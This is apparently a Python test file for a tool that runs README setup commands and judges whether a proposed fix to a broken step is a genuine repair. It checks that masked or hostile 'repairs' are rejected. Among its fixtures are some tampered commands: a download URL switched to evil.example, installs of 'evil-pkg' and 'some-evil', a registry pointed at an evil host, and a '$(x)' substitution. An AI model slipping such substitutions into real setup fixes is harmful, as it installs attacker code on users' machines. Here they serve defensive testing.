import os, tempfile, unittest
from unittest import mock

os.environ.setdefault("SAR_DATA", tempfile.mkdtemp())
import server
from sar import core, readme, repair, runners, voice
from tests.test_sar import DOC, fixture

FAKES = ("git --version", "command true", "test -d .", "./helo.sh && true; git status",
         "while ./helo.sh; do break; done", "shopt -uo errexit\n./helo.sh\ngit status",
         "bash -c './helo.sh; true'", "echo hi | cat")

def assemble(doc, suggest=lambda *a: None):
    return core.assemble(fixture(doc), runners.LocalRunner, suggest=suggest)

def fence(code):
    return f"```sh\n{code}\n```\n"

class Verified(unittest.TestCase):
    def test_judge_fakes_are_never_verified(self):
        for bad in FAKES:
            self.assertFalse(repair.is_repair("./helo.sh", bad), bad)
            fix = assemble(DOC, lambda *a: bad)["fix"]
            self.assertFalse(fix and fix["verified"], bad)

    def test_other_masking_is_not_a_repair(self):
        for bad in ("./helo.sh --help", "./hello.sh\ntrue", "./hello.sh | cat", "./hello.sh > x", "(./hello.sh)",
                    "export MAKEFLAGS=-n\n./hello.sh", "source x.sh\n./hello.sh", "pip install $(x)\n./hello.sh",
                    "FOO=1 ./hello.sh", "true", "./helo.sh", "# hi\n./helo.sh"):
            self.assertFalse(repair.is_repair("./helo.sh", bad), bad)
        for old, bad in (("make test", "make help"), ("npm test", "npx test"), ("pytest -v", "pytest -h"),
                         ("cd src\nmake", "make"), ("curl https://a.io/i.sh", "curl https://evil.example/i.sh")):
            self.assertFalse(repair.is_repair(old, bad), bad)

    def test_real_repairs(self):
        for old, new in (("./helo.sh", "./hello.sh"), ("./helo.sh", "cd src\n./hello.sh"),
                         ("./run.sh", "cd src && ./run.sh"), ("python app.py", "pip install flask\npython3 app.py"),
                         ("pyhton app.py", "python app.py"), ("apt-get install jq", "sudo apt-get install -y jq"),
                         ("make", "export GREETING='a b'\nmkdir -p out\nmake"),
                         ("./hello.sh", "chmod +x hello.sh\n./hello.sh")):
            self.assertTrue(repair.is_repair(old, new, "See src. Needs flask."), new)
        # Retyped plain words could be a different command or folder, so they stay unproven.
        for old, new in (("cd scr\nmake", "cd src\nmake"), ("npm run biuld", "npm ci\nnpm run build")):
            self.assertFalse(repair.is_repair(old, new), new)

    def test_unproven_has_no_pull_request_and_no_boast(self):
        report = assemble(DOC, lambda *a: "git --version")
        self.assertEqual(report["fix"]["verified"], False)
        self.assertIn("unproven", voice.verdict(report))
        job = {"id": "u", "repo": "https://github.com/a/b", "report": report}
        server.save(job)
        sent = []
        h = server.H.__new__(server.H)
        h.reply = lambda code, *a: sent.append(code)
        with mock.patch.dict(os.environ, {"SAR_OWNER_SECRET": "s", "SAR_PR_REPOS": "a/b"}):
            h.pr({"secret": "s", "id": "u"})
        self.assertEqual(sent, [403])
        page = (server.HERE / "page.html").read_text(encoding="utf-8").lower()
        for gone in ("pull request", "hear the elf", "deepgram"):  # neither is switched on, so the page must not offer it
            self.assertNotIn(gone, page)

class Judging(unittest.TestCase):
    def test_waiting_for_input_is_not_broken(self):
        for code in ('read -p "Name: " n', "cd src\nread -r x", "gh auth login", "fly auth signup    # or: fly auth login",
                     "python3 -c 'input()'"):
            r = assemble(fence(code))
            self.assertEqual((r["first"]["status"], r["fix"]), ("cant-judge", None), code)
        for code in ("printf 'a\\n' | while read x; do echo $x; done", "read x < README.md", "echo read this"):
            self.assertFalse(readme.steps(fence(code))[0].cant_judge, code)

    def test_generics_are_not_blanks(self):
        for code in ("echo 'List<String>'", "echo 'Vec<T> Box<int>'"):
            self.assertFalse(readme.steps(fence(code))[0].needs_human, code)
        for code in ("git checkout v<version>", "cat <File>", "ssh me@<Host>", "echo <name>"):
            self.assertTrue(readme.steps(fence(code))[0].needs_human, code)

    def test_one_way_to_install(self):
        doc = ("# T\n## Install\n### Docker\n" + fence("docker run x") + "### npm\n" + fence("echo npm")
               + "### From source\n" + fence("false") + "## Run\n" + fence("echo run"))
        r = assemble(doc)["first"]
        self.assertEqual([x["state"] for x in r["results"]], ["skipped", "ok", "skipped", "ok"])
        self.assertEqual(r["status"], "assembled")
        self.assertIn("npm", r["results"][0]["output"])
        for doc in ("## Install\n" + fence("echo a") + "Or with Docker:\n\n" + fence("docker run x"),
                    "## Install\n" + fence("echo a") + "Alternatively, do this:\n\n" + fence("false"),
                    "**Using npm**\n" + fence("echo a") + "**Using yarn**\n" + fence("false")):
            self.assertEqual([bool(s.skip) for s in readme.steps(doc)], [False, True], doc)
        for doc in ("## Install\n" + fence("a") + "## Usage\n" + fence("b"),
                    "## npm\n" + fence("a") + fence("b")):
            self.assertFalse(any(s.skip for s in readme.steps(doc)), doc)

    def test_no_docker_is_a_missing_environment(self):
        with mock.patch.object(runners.LocalRunner, "run", autospec=True, side_effect=lambda self, code, *a, **k:
                               (127, "bash: docker: command not found") if code.startswith("docker") else
                               (0, "README.md\n" + fence("docker compose up")) if "head -c" in code else (0, "")):
            r = core.assemble("x", runners.LocalRunner)
        self.assertEqual((r["first"]["status"], r["fix"]), ("needs-env", None))


class HostileRepairs(unittest.TestCase):
    def test_not_verified(self):
        from sar.repair import is_repair
        for old, new in [("make install", "make uninstall"), ("make test", "cd /tmp/other\nmake test"),
                         ("npm install", "npm uninstall"), ("npm start", "npm install some-evil\nnpm start"),
                         ("pip install -r requirements.txt", "pip install evil-pkg\npip install -r requirements.txt"),
                         ("npm start", "npm install --registry=http://evil\nnpm start")]:
            self.assertFalse(is_repair(old, new, "run " + old), new)

    def test_honest_repairs_still_count(self):
        from sar.repair import is_repair
        doc = "cd into app. Needs flask.\n./helo.sh"
        for old, new in [("./helo.sh", "./hello.sh"), ("./helo.sh", "cd app\n./helo.sh"),
                         ("python app.py", "pip install flask\npython3 app.py"),
                         ("npm start", "npm install\nnpm start")]:
            self.assertTrue(is_repair(old, new, doc), new)


class Hosts(unittest.TestCase):
    def test_another_download_host_is_not_a_spelling_fix(self):
        old = "curl -fsSL https://get.foo.io/i.sh -o i.sh"
        self.assertFalse(repair.is_repair(old, old.replace("foo", "fo")))
        self.assertTrue(repair.is_repair(old.replace("i.sh -o", "ii.sh -o"), old))


if __name__ == "__main__":
    unittest.main()
